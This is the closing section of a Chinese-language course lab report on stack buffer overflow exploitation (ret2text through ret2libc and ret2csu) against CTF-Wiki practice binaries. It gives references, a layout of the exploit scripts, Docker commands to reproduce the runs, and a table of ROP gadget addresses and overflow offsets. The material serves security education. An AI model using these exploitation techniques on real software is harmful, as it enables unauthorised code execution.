1. CTF-Wiki. *ret2text / ret2shellcode / ret2syscall / ret2libc*. <https://ctf-wiki.org/pwn/linux/user-mode/stackoverflow/x86/>
2. CTF-Wiki. *中级 ROP（ret2csu）*. <https://ctf-wiki.org/pwn/linux/user-mode/stackoverflow/x86/medium-rop/>
3. CTF-Wiki. *ctf-challenges 题目仓库*. <https://github.com/ctf-wiki/ctf-challenges>
4. HITCON Training. *level5 / ret2csu*. <https://github.com/scwuaptx/HITCON-Training>
5. pwntools Documentation. <https://docs.pwntools.com/>
6. System V Application Binary Interface, AMD64 Architecture Processor Supplement.
7. Linux `elf_read_implies_exec` / `READ_IMPLIES_EXEC` 相关内核实现（`arch/x86/include/asm/elf.h`）。

---

## 附录 A　目录结构

```text
.                                # 仓库根目录 = Lab 2A 项目
├── Dockerfile                   # Ubuntu 20.04 + gcc-multilib + pwntools
├── README.md                    # 项目说明与复现入口
├── binaries/                    # 7 个题目二进制
│   ├── ret2text  ret2shellcode  ret2syscall
│   ├── ret2libc1 ret2libc2 ret2libc3
│   ├── level5
│   └── legacy/                  # 修复前的损坏文件（留档）
├── src/solution/
│   ├── common.py                # 公共参数与 shell 验证
│   ├── exp_ret2text.py
│   ├── exp_ret2shellcode.py
│   ├── exp_ret2syscall.py
│   ├── exp_ret2libc1.py
│   ├── exp_ret2libc2.py         # --scheme a|b
│   ├── exp_ret2libc3.py         # --off2 104
│   ├── exp_ret2csu.py           # 附加题
│   ├── static_report.py         # checksec/符号/gadget/libc 证据
│   ├── gdb_offsets.sh           # gdb 动态偏移测量
│   ├── collect_evidence.sh      # 一键复现
│   └── source/                  # 官方 C 源码（带出处）
├── evidence/                    # 真实运行日志与静态分析输出
├── docs/
│   ├── experiment2A.md          # 实验要求整理
│   ├── report.md                # 本报告
│   ├── report.pdf               # 打印版
│   └── demo.mp4                 # 演示视频（43 秒，7 个案例）
├── tools/                       # 报告与视频生成脚本
└── submission/                  # 按课程命名规则打包的提交文件
```

## 附录 B　复现方法

```bash
# 构建镜像（在仓库根目录）
docker build --platform linux/amd64 -t sss-lab2a .

# 进入容器
docker run --rm -it --platform linux/amd64 \
  -v "$PWD":/pwn -w /pwn sss-lab2a

# 单个案例
cd src/solution
python3 exp_ret2text.py --cmd 'echo PWNED; id'

# 全部案例（ret2shellcode 需 --compat 与原生内核语义）
bash collect_evidence.sh
```

在原生 x86_64 Linux 上，ret2shellcode 使用：

```bash
python3 exp_ret2shellcode.py --compat --cmd 'echo PWNED; id'
```

## 附录 C　地址与偏移速查表

| 项目 | 地址 / 偏移 |
|---|---|
| 基础题返回地址偏移 | `112`（`0x70`） |
| ret2text 目标 | `0x0804863a` |
| ret2shellcode `buf2` | `0x0804a080` |
| ret2syscall `pop eax; ret` | `0x080bb196` |
| ret2syscall `pop edx; pop ecx; pop ebx; ret` | `0x0806eb90` |
| ret2syscall `int 0x80` | `0x08049421` |
| ret2syscall `/bin/sh` | `0x080be408` |
| ret2libc1 `system@plt` | `0x08048460` |
| ret2libc1 `/bin/sh` | `0x08048720` |
| ret2libc2 `gets@plt` / `system@plt` / `buf2` | `0x08048460` / `0x08048490` / `0x0804a080` |
| ret2libc2 `pop ebx; ret` | `0x0804843d` |
| ret2libc3 `puts@plt` / `puts@got` / `main` | `0x08048460` / `0x0804a018` / `0x08048618` |
| ret2libc3 第二阶段偏移 | `104`（`0x68`） |
| level5 溢出偏移 | `136`（`0x88`） |
| level5 `csu_end` / `csu_front` | `0x40061a` / `0x400600` |
| level5 `write@got` / `read@got` / `bss` | `0x601018` / `0x601020` / `0x601040` |
